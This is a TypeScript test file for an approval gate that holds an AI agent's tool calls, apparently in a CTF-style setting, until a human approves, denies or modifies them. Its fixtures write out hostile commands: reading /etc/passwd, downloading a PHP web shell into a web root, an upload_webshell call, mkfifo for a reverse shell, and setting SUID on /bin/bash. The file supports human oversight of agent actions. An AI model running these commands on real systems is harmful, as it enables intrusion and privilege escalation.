import { beforeEach, describe, expect, mock, test } from "bun:test"
import { __setCoreSafetyStateForTest } from "../global-safety-state"

// Mock requestHostBridge —— 容器侧 approval-gate 通过它发起审批往返并冻结 tool_call。
// 测试用例覆盖：approve→放行(原 input)、deny→{block}、超时/IPC 失败→deny、modify→改 input 后放行。
//
// 注意：approval-gate 顶部有「全局安全开关关闭 → 短路放行」分支（读 settings.json）。
// 这些用例验证的是"开关开时"的 IPC 往返/放行/阻断语义，故 beforeEach 强制注入 enabled=true，
// 隔离真实磁盘状态（工作树默认 enabled=false，否则全部短路 undefined、IPC 永不触发）。

interface HostBridgeCall {
    action: string
    params: unknown
    timeoutMs: number
}

let nextResponse: (() => unknown) | (() => never) | null = null
const calls: HostBridgeCall[] = []

const requestHostBridge = mock(async (action: string, params: unknown, timeoutMs: number) => {
    calls.push({ action, params, timeoutMs })
    if (!nextResponse) throw new Error("no response configured")
    return nextResponse()
})

mock.module("../../challenge/host-bridge-client", () => ({
    requestHostBridge,
}))

const { approvalGateExtension } = await import("./approval-gate")

interface HandlerMap {
    [event: string]: Array<(event: any, ctx: any) => Promise<unknown> | unknown>
}
function createHarness() {
    const handlers: HandlerMap = {}
    const sent: unknown[] = []
    return {
        pi: {
            on(event: string, handler: (event: any, ctx: any) => unknown) {
                handlers[event] ??= []
                handlers[event].push(handler)
            },
            sendMessage(message: unknown) {
                sent.push(message)
            },
        },
        async emit(event: string, evt: any, ctx: any): Promise<unknown> {
            for (const handler of handlers[event] ?? []) {
                const result = await handler(evt, ctx)
                if (result !== undefined) return result
            }
            return undefined
        },
        sent,
    }
}

const TMP = "/tmp/approval-gate-test"

describe("approvalGateExtension", () => {
    beforeEach(() => {
        calls.length = 0
        nextResponse = null
        __setCoreSafetyStateForTest({ enabled: true, disabled: false, mode: "enforce" })
    })

    test("ungated tool_call passes through without IPC (no approve roundtrip)", async () => {
        const ext = approvalGateExtension({ workspaceRoot: TMP, agentRole: "main" })
        const h = createHarness()
        ext(h.pi as any)
        const input = { command: "cat /etc/passwd" }
        const result = await h.emit("tool_call", { toolName: "bash", input }, {})
        expect(result).toBeUndefined()
        expect(calls).toHaveLength(0)
    })

    test("approved → releases original frozen input (single-shot)", async () => {
        nextResponse = () => ({ decision: "approved", approver: "user", reason: "ok" })
        const ext = approvalGateExtension({ workspaceRoot: TMP, agentRole: "main" })
        const h = createHarness()
        ext(h.pi as any)
        const input = { command: "curl -o /var/www/html/x.php http://t/s.php" }
        const result = await h.emit("tool_call", { toolName: "bash", input }, {})
        expect(result).toBeUndefined()
        expect(calls).toHaveLength(1)
        expect(calls[0]!.action).toBe("safety_check_request")
        expect(calls[0]!.timeoutMs).toBe(600_000)
        // input 被冻结不改
        expect(input.command).toBe("curl -o /var/www/html/x.php http://t/s.php")
    })

    test("denied → returns {block:true}", async () => {
        nextResponse = () => ({ decision: "denied", approber: "user", reason: "用户拒绝" })
        const ext = approvalGateExtension({ workspaceRoot: TMP, agentRole: "subagent" })
        const h = createHarness()
        ext(h.pi as any)
        const input = { target_url: "http://target.local/up.php", payload: "s.php" }
        const result = (await h.emit("tool_call", { toolName: "upload_webshell", input }, {})) as { block: boolean; reason: string }
        expect(result).toBeDefined()
        expect(result.block).toBe(true)
        expect(result.reason).toContain("拒绝")
    })

    test("IPC failure/timeout → safe-deny (block, never silently release critical)", async () => {
        nextResponse = () => {
            throw new Error("host bridge timeout: safety_check_request")
        }
        const ext = approvalGateExtension({ workspaceRoot: TMP, agentRole: "main" })
        const h = createHarness()
        ext(h.pi as any)
        const input = { command: "mkfifo /tmp/f" }
        const result = (await h.emit("tool_call", { toolName: "bash", input }, {})) as { block: boolean; reason: string }
        expect(result).toBeDefined()
        expect(result.block).toBe(true)
        expect(result.reason).toContain("IPC")
    })

    test("modified → rewrites event.input.command in place and releases", async () => {
        nextResponse = () => ({ decision: "modified", approver: "user", modifiedCommand: "chmod 755 /bin/bash" })
        const ext = approvalGateExtension({ workspaceRoot: TMP, agentRole: "main" })
        const h = createHarness()
        ext(h.pi as any)
        // chmod 4755 设 SUID → gate=true（提权写），可被人工 modify 降级为普通权限
        const input = { command: "chmod 4755 /bin/bash" }
        const result = await h.emit("tool_call", { toolName: "bash", input }, {})
        expect(result).toBeUndefined()
        expect(input.command).toBe("chmod 755 /bin/bash")
    })

    test("deferred → treated as denied (block)", async () => {
        nextResponse = () => ({ decision: "deferred", reason: "稍后" })
        const ext = approvalGateExtension({ workspaceRoot: TMP, agentRole: "main" })
        const h = createHarness()
        ext(h.pi as any)
        const input = { command: "chmod 4755 /bin/bash" }
        const result = (await h.emit("tool_call", { toolName: "bash", input }, {})) as { block: boolean }
        expect(result).toBeDefined()
        expect(result.block).toBe(true)
    })

    test("passes solverId + agentRole + classification through IPC params", async () => {
        process.env.TCH_SOLVER_ID = "solver-xyz"
        nextResponse = () => ({ decision: "approved", approver: "user" })
        const ext = approvalGateExtension({ workspaceRoot: TMP, agentRole: "main" })
        const h = createHarness()
        ext(h.pi as any)
        await h.emit("tool_call", { toolName: "upload_webshell", input: { target_url: "http://t/u" } }, {})
        const params = calls[0]!.params as Record<string, unknown>
        expect(params.solverId).toBe("solver-xyz")
        expect(params.agentRole).toBe("main")
        expect(params.classification).toBe("critical")
        expect(params.category).toBe("webshell_upload")
        delete process.env.TCH_SOLVER_ID
    })
})
